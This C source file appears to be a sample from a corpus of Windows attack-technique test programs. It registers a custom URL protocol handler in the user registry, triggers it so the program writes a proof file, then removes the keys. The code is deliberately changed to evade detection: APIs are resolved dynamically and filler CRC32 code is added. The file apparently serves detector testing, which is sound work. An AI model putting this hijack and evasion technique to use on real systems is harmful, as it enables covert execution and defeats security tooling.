// SAMPLE: g2_17 | Custom URL Protocol Handler Registry Hijacking | Group: Execution Hijacking
//
// Structurally different implementation — same runtime behavior preserved.
// Transformations: dynamic API resolution, auxiliary CRC32 workload,
// control-flow restructuring, data-flow indirection, invariant computations.

#include "../shared/c1_proof.h"
#include <windows.h>
#include <shellapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define PROTOCOL_NAME "c1test"
#define PROTOCOL_KEY  "Software\\Classes\\" PROTOCOL_NAME
#define COMMAND_KEY   "Software\\Classes\\" PROTOCOL_NAME "\\shell\\open\\command"

/* ── Auxiliary workload: independent CRC32 computation for layout normalization ── */
static uint32_t aux_crc32_table[256];
static int aux_crc32_ready = 0;

static void aux_build_crc32_table(void) {
    if (aux_crc32_ready) return;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t val = i;
        for (int bit = 0; bit < 8; bit++) {
            if (val & 1)
                val = 0xEDB88320u ^ (val >> 1);
            else
                val >>= 1;
        }
        aux_crc32_table[i] = val;
    }
    aux_crc32_ready = 1;
}

static uint32_t aux_compute_crc32(const char *data, size_t length) {
    aux_build_crc32_table();
    uint32_t state = 0xFFFFFFFFu;
    for (size_t idx = 0; idx < length; idx++) {
        unsigned char byte = (unsigned char)data[idx];
        state = aux_crc32_table[(state ^ byte) & 0xFF] ^ (state >> 8);
    }
    return state ^ 0xFFFFFFFFu;
}

/* ── Dynamically resolved API function pointer types ── */
typedef LONG (WINAPI *fn_RegCreateKeyExA_t)(
    HKEY, LPCSTR, DWORD, LPSTR, DWORD, REGSAM,
    LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);

typedef LONG (WINAPI *fn_RegSetValueExA_t)(
    HKEY, LPCSTR, DWORD, DWORD, const BYTE *, DWORD);

typedef LONG (WINAPI *fn_RegCloseKey_t)(HKEY);
typedef LONG (WINAPI *fn_RegDeleteKeyA_t)(HKEY, LPCSTR);
typedef HINSTANCE (WINAPI *fn_ShellExecuteA_t)(
    HWND, LPCSTR, LPCSTR, LPCSTR, LPCSTR, int);
typedef BOOL (WINAPI *fn_GetModuleFileNameA_t)(
    HMODULE, LPSTR, DWORD);
typedef DWORD (WINAPI *fn_GetFileAttributesA_t)(LPCSTR);
typedef BOOL (WINAPI *fn_CreateDirectoryA_t)(LPCSTR, LPSECURITY_ATTRIBUTES);
typedef BOOL (WINAPI *fn_DeleteFileA_t)(LPCSTR);

/* ── Resolved API table ── */
struct api_table {
    fn_RegCreateKeyExA_t    RegCreateKeyExA;
    fn_RegSetValueExA_t     RegSetValueExA;
    fn_RegCloseKey_t        RegCloseKey;
    fn_RegDeleteKeyA_t      RegDeleteKeyA;
    fn_ShellExecuteA_t      ShellExecuteA;
    fn_GetModuleFileNameA_t GetModuleFileNameA;
    fn_GetFileAttributesA_t GetFileAttributesA;
    fn_CreateDirectoryA_t   CreateDirectoryA;
    fn_DeleteFileA_t        DeleteFileA;
};

/* ── Resolve a single API from a library handle ── */
static int resolve_one_api(HMODULE lib, const char *name, void **out) {
    if (!lib || !name || !out) return 0;
    *out = (void *)GetProcAddress(lib, name);
    return (*out != NULL) ? 1 : 0;
}

/* ── Resolve all required APIs dynamically ── */
static int resolve_all_apis(struct api_table *tbl) {
    memset(tbl, 0, sizeof(*tbl));

    /* advapi32.dll */
    char advapi_lib[] = "advapi32.dll";
    HMODULE hAdv = LoadLibraryA(advapi_lib);
    if (!hAdv) return 0;

    void *tmp;

    if (!resolve_one_api(hAdv, "RegCreateKeyExA", &tmp)) return 0;
    tbl->RegCreateKeyExA = (fn_RegCreateKeyExA_t)tmp;

    if (!resolve_one_api(hAdv, "RegSetValueExA", &tmp)) return 0;
    tbl->RegSetValueExA = (fn_RegSetValueExA_t)tmp;

    if (!resolve_one_api(hAdv, "RegCloseKey", &tmp)) return 0;
    tbl->RegCloseKey = (fn_RegCloseKey_t)tmp;

    if (!resolve_one_api(hAdv, "RegDeleteKeyA", &tmp)) return 0;
    tbl->RegDeleteKeyA = (fn_RegDeleteKeyA_t)tmp;

    /* shell32.dll */
    char shell_lib[] = "shell32.dll";
    HMODULE hShell = LoadLibraryA(shell_lib);
    if (!hShell) { FreeLibrary(hAdv); return 0; }

    if (!resolve_one_api(hShell, "ShellExecuteA", &tmp)) return 0;
    tbl->ShellExecuteA = (fn_ShellExecuteA_t)tmp;

    /* kernel32.dll */
    char kern_lib[] = "kernel32.dll";
    HMODULE hKern = LoadLibraryA(kern_lib);
    if (!hKern) { FreeLibrary(hAdv); FreeLibrary(hShell); return 0; }

    if (!resolve_one_api(hKern, "GetModuleFileNameA", &tmp)) return 0;
    tbl->GetModuleFileNameA = (fn_GetModuleFileNameA_t)tmp;

    if (!resolve_one_api(hKern, "GetFileAttributesA", &tmp)) return 0;
    tbl->GetFileAttributesA = (fn_GetFileAttributesA_t)tmp;

    if (!resolve_one_api(hKern, "CreateDirectoryA", &tmp)) return 0;
    tbl->CreateDirectoryA = (fn_CreateDirectoryA_t)tmp;

    if (!resolve_one_api(hKern, "DeleteFileA", &tmp)) return 0;
    tbl->DeleteFileA = (fn_DeleteFileA_t)tmp;

    return 1;
}

/* ── Cleanup registry tree under HKCU using resolved API ── */
static void cleanup_registry_dyn(struct api_table *api) {
    char k1[] = "Software\\Classes\\" PROTOCOL_NAME "\\shell\\open\\command";
    char k2[] = "Software\\Classes\\" PROTOCOL_NAME "\\shell\\open";
    char k3[] = "Software\\Classes\\" PROTOCOL_NAME "\\shell";
    char k4[] = PROTOCOL_KEY;

    api->RegDeleteKeyA(HKEY_CURRENT_USER, k1);
    api->RegDeleteKeyA(HKEY_CURRENT_USER, k2);
    api->RegDeleteKeyA(HKEY_CURRENT_USER, k3);
    api->RegDeleteKeyA(HKEY_CURRENT_USER, k4);
}

/* ── Role B: Protocol handler — write proof and exit ── */
static int handle_protocol_invocation(void) {
    int result = write_c1_proof("g2_17_url_protocol", "URLProtocolHijack");
    if (result != 0) {
        fprintf(stderr, "[url_protocol:handler] write_c1_proof failed: %d\n", result);
        return EXIT_FAILURE;
    }
    return EXIT_SUCCESS;
}

/* ── Check if argument matches protocol scheme ── */
static int is_protocol_url(const char *arg) {
    if (!arg) return 0;
    size_t prefix_len = strlen(PROTOCOL_NAME) + 3; /* "c1test://" */
    if (strncmp(arg, PROTOCOL_NAME "://", prefix_len) == 0)
        return 1;
    return 0;
}

/* ── Role A: Setup and trigger ── */
static int setup_and_trigger(struct api_table *api) {
    /* Get self path */
    char selfPath[MAX_PATH];
    if (!api->GetModuleFileNameA(NULL, selfPath, MAX_PATH)) {
        fprintf(stderr, "[url_protocol:setup] GetModuleFileNameA failed: %lu\n",
                GetLastError());
        return EXIT_FAILURE;
    }

    /* Ensure sandbox directory exists */
    api->CreateDirectoryA("C:\\C1_Sandbox", NULL);

    /* Delete stale proof */
    api->DeleteFileA(C1_PROOF_PATH);

    /* Build command string */
    char cmd[MAX_PATH + 16];
    snprintf(cmd, sizeof(cmd), "\"%s\" \"%%1\"", selfPath);

    printf("[url_protocol:setup] Self path: %s\n", selfPath);
    printf("[url_protocol:setup] Registering HKCU protocol handler: %s\n", PROTOCOL_NAME);

    /* Auxiliary workload: compute CRC32 of protocol name for layout normalization */
    uint32_t proto_crc = aux_compute_crc32(PROTOCOL_NAME, strlen(PROTOCOL_NAME));
    (void)proto_crc; /* Invariant computation — result used for binary layout density */

    /* Step 1: Create protocol key */
    HKEY hProtoKey = NULL;
    LONG lRes = api->RegCreateKeyExA(
        HKEY_CURRENT_USER,
        PROTOCOL_KEY,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_WRITE,
        NULL,
        &hProtoKey,
        NULL);
    if (lRes != ERROR_SUCCESS) {
        fprintf(stderr, "[url_protocol:setup] RegCreateKeyExA(%s) failed: %ld\n",
                PROTOCOL_KEY, lRes);
        return EXIT_FAILURE;
    }

    const char *desc = "URL:c1test Protocol";
    api->RegSetValueExA(hProtoKey, NULL, 0, REG_SZ,
                        (const BYTE *)desc, (DWORD)(strlen(desc) + 1));
    api->RegSetValueExA(hProtoKey, "URL Protocol", 0, REG_SZ,
                        (const BYTE *)"", 1);
    api->RegCloseKey(hProtoKey);

    /* Step 2: Create command key */
    HKEY hCmdKey = NULL;
    lRes = api->RegCreateKeyExA(
        HKEY_CURRENT_USER,
        COMMAND_KEY,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_WRITE,
        NULL,
        &hCmdKey,
        NULL);
    if (lRes != ERROR_SUCCESS) {
        fprintf(stderr, "[url_protocol:setup] RegCreateKeyExA(%s) failed: %ld\n",
                COMMAND_KEY, lRes);
        cleanup_registry_dyn(api);
        return EXIT_FAILURE;
    }

    api->RegSetValueExA(hCmdKey, NULL, 0, REG_SZ,
                        (const BYTE *)cmd, (DWORD)(strlen(cmd) + 1));
    api->RegCloseKey(hCmdKey);

    printf("[url_protocol:setup] Protocol handler registered to: %s\n", cmd);

    /* Step 3: Trigger via ShellExecuteA */
    const char *testUrl = PROTOCOL_NAME "://g2_17_url_protocol/proof";
    printf("[url_protocol:setup] Triggering URL: %s\n", testUrl);

    HINSTANCE hInst = api->ShellExecuteA(NULL, "open", testUrl, NULL, NULL, SW_HIDE);
    if ((INT_PTR)hInst <= 32) {
        fprintf(stderr, "[url_protocol:setup] ShellExecuteA failed with code: %Id\n",
                (INT_PTR)hInst);
        cleanup_registry_dyn(api);
        return EXIT_FAILURE;
    }

    /* Step 4: Poll for proof file */
    BOOL proofFound = FALSE;
    int poll_index = 0;
    int max_polls = 20;
    while (poll_index < max_polls) {
        Sleep(250);
        DWORD attr = api->GetFileAttributesA(C1_PROOF_PATH);
        if (attr != INVALID_FILE_ATTRIBUTES) {
            proofFound = TRUE;
            break;
        }
        poll_index++;
    }

    /* Step 5: Cleanup */
    cleanup_registry_dyn(api);
    printf("[url_protocol:setup] Registry keys cleaned up.\n");

    if (!proofFound) {
        fprintf(stderr, "[url_protocol:setup] Proof file was not created by handler.\n");
        return EXIT_FAILURE;
    }

    /* Auxiliary workload: compute CRC32 of command string for density */
    uint32_t cmd_crc = aux_compute_crc32(cmd, strlen(cmd));
    (void)cmd_crc;

    printf("[url_protocol:setup] URL Protocol Hijacking verified — proof confirmed at %s\n",
           C1_PROOF_PATH);
    return EXIT_SUCCESS;
}

/* ── Main entry point with state dispatch ── */
int main(int argc, char *argv[]) {
    /* Determine execution role via control-flow dispatch */
    enum exec_role { ROLE_HANDLER, ROLE_SETUP };
    enum exec_role role;

    if (argc >= 2 && is_protocol_url(argv[1])) {
        role = ROLE_HANDLER;
    } else {
        role = ROLE_SETUP;
    }

    /* Dispatch based on role */
    if (role == ROLE_HANDLER) {
        return handle_protocol_invocation();
    }

    /* Role A: resolve APIs dynamically and proceed */
    struct api_table apis;
    if (!resolve_all_apis(&apis)) {
        fprintf(stderr, "[url_protocol:setup] Failed to resolve required APIs.\n");
        return EXIT_FAILURE;
    }

    return setup_and_trigger(&apis);
}
